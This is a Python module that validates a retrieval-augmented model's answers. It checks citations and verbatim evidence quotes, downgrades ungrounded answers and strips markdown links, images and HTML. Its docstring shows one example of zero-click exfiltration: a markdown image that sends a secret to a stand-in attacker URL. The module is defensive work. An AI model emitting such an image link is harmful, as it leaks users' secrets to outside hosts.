"""Deterministic post-generation validation of model answers.

The model's output is untrusted. Before anything is shown as an answer:
1. citations ``[S#]`` must name a source that was actually supplied (others removed);
2. evidence quotes must be verbatim (whitespace/case-insensitive) substrings of the
   cited source, otherwise they are dropped - so every quote shown is real text;
3. sentences without any citation are reported as unsupported;
4. ``answered`` with zero valid citations is downgraded to ``insufficient``;
5. Markdown is neutralised: raw HTML removed, links and images reduced to their text
   (prevents zero-click exfiltration such as ``![](https://attacker/?q=secret)``).
"""

from __future__ import annotations

import html
import json
import re
import unicodedata
from collections.abc import Sequence
from dataclasses import dataclass, field
from typing import Any, Literal

AnswerStatus = Literal["answered", "insufficient", "conflict"]
INSUFFICIENT_MESSAGE = (
    "The available documents do not contain enough information to answer this question."
)

_CITATION_GROUP = re.compile(r"\[\s*(S\d+(?:\s*,\s*S\d+)*)\s*\]")
_IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_LINK = re.compile(r"\[([^\]]+)\]\((?:[^)(]|\([^)]*\))*\)")
_REF_LINK_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*\S+.*$", re.MULTILINE)
_AUTOLINK = re.compile(r"<((?:https?|ftp|mailto|data|javascript):[^>\s]*)>", re.IGNORECASE)
_HTML_TAG = re.compile(r"</?[A-Za-z][^>]*>")
_SENTENCE = re.compile(r"(?<=[.!?])\s+(?=[A-Z0-9\"'(])|\n+")
_WS = re.compile(r"\s+")
# Typographic quotes -> ASCII, so quotes match regardless of the source's punctuation.
_QUOTES = str.maketrans({"\u2018": "'", "\u2019": "'", "\u201c": '"', "\u201d": '"'})


@dataclass(frozen=True, slots=True)
class SourceRef:
    sid: str  # "S1"
    text: str


@dataclass
class Evidence:
    source: str
    quote: str


@dataclass
class Conflict:
    topic: str
    sources: list[str]
    note: str


@dataclass
class ValidatedAnswer:
    status: AnswerStatus
    answer_markdown: str
    evidence: list[Evidence]
    explanation: str
    conflicts: list[Conflict]
    cited_sources: list[str]
    unsupported_citations_removed: int = 0
    invalid_quotes_removed: int = 0
    unsupported_sentences: list[str] = field(default_factory=list)
    parse_error: bool = False


def _norm(text: str) -> str:
    text = unicodedata.normalize("NFKC", html.unescape(text))
    text = text.translate(_QUOTES)
    return _WS.sub(" ", text).strip().lower()


def quote_in(quote: str, source_text: str) -> bool:
    """True if ``quote`` occurs verbatim in the source (ignoring whitespace/case/quote style)."""
    return bool(quote.strip()) and _norm(quote) in _norm(source_text)


def sanitize_markdown(text: str) -> str:
    text = _IMAGE.sub(r"\1", text)
    text = _LINK.sub(r"\1", text)
    text = _REF_LINK_DEF.sub("", text)
    text = _AUTOLINK.sub(r"\1", text)
    text = _HTML_TAG.sub("", text)
    return text.strip()


def clean_citations(text: str, valid: set[str]) -> tuple[str, list[str], int]:
    cited: list[str] = []
    removed = 0

    def repl(match: re.Match[str]) -> str:
        nonlocal removed
        ids = [i.strip() for i in match.group(1).split(",")]
        kept = [i for i in ids if i in valid]
        removed += len(ids) - len(kept)
        for i in kept:
            if i not in cited:
                cited.append(i)
        return "".join(f"[{i}]" for i in kept)

    cleaned = _CITATION_GROUP.sub(repl, text)
    cleaned = re.sub(r"[ \t]+([.,;:!?])", r"\1", cleaned)  # space left before punctuation
    return re.sub(r"[ \t]{2,}", " ", cleaned).strip(), cited, removed


def _uncited_sentences(text: str) -> list[str]:
    sentences = [s.strip() for s in _SENTENCE.split(text) if s.strip()]
    result = []
    for sentence in sentences:
        bare = sentence.strip("*_-#> ")
        if len(bare) < 25 or bare.endswith(":"):  # headings, list intros, short connectives
            continue
        if not _CITATION_GROUP.search(sentence):
            result.append(sentence)
    return result


def validate_answer(raw_text: str, sources: Sequence[SourceRef]) -> ValidatedAnswer:
    by_id = {s.sid: s for s in sources}
    try:
        data: dict[str, Any] = json.loads(raw_text)
        if not isinstance(data, dict):
            raise ValueError("not an object")
    except ValueError:
        return ValidatedAnswer(
            "insufficient", INSUFFICIENT_MESSAGE, [], "", [], [], parse_error=True
        )

    raw_status = data.get("status")
    status: AnswerStatus = (
        raw_status if raw_status in ("answered", "insufficient", "conflict") else "insufficient"
    )
    answer, cited, removed = clean_citations(
        sanitize_markdown(str(data.get("answer_markdown", ""))), set(by_id)
    )

    evidence: list[Evidence] = []
    invalid_quotes = 0
    for item in data.get("evidence") or []:
        if not isinstance(item, dict):
            invalid_quotes += 1
            continue
        sid, quote = str(item.get("source", "")).strip(), str(item.get("quote", "")).strip()
        source = by_id.get(sid)
        if source is None or not quote_in(quote, source.text):
            invalid_quotes += 1
            continue
        evidence.append(Evidence(sid, quote))

    conflicts = []
    for item in data.get("conflicts") or []:
        if isinstance(item, dict):
            ids = [str(s).strip() for s in item.get("sources") or [] if str(s).strip() in by_id]
            if len(ids) >= 2:
                conflicts.append(
                    Conflict(
                        str(item.get("topic", ""))[:200],
                        ids,
                        sanitize_markdown(str(item.get("note", "")))[:1000],
                    )
                )

    explanation, _, explanation_removed = clean_citations(
        sanitize_markdown(str(data.get("explanation", ""))), set(by_id)
    )
    removed += explanation_removed

    if status in ("answered", "conflict") and not cited:
        # A claimed answer without a single valid citation is not grounded.
        status, answer, evidence, conflicts = "insufficient", INSUFFICIENT_MESSAGE, [], []
    if status == "conflict" and not conflicts:
        status = "answered"
    if status == "insufficient":
        evidence, conflicts = [], []
        answer = answer or INSUFFICIENT_MESSAGE

    return ValidatedAnswer(
        status=status,
        answer_markdown=answer,
        evidence=evidence,
        explanation=explanation,
        conflicts=conflicts,
        cited_sources=cited,
        unsupported_citations_removed=removed,
        invalid_quotes_removed=invalid_quotes,
        unsupported_sentences=_uncited_sentences(answer) if status != "insufficient" else [],
    )
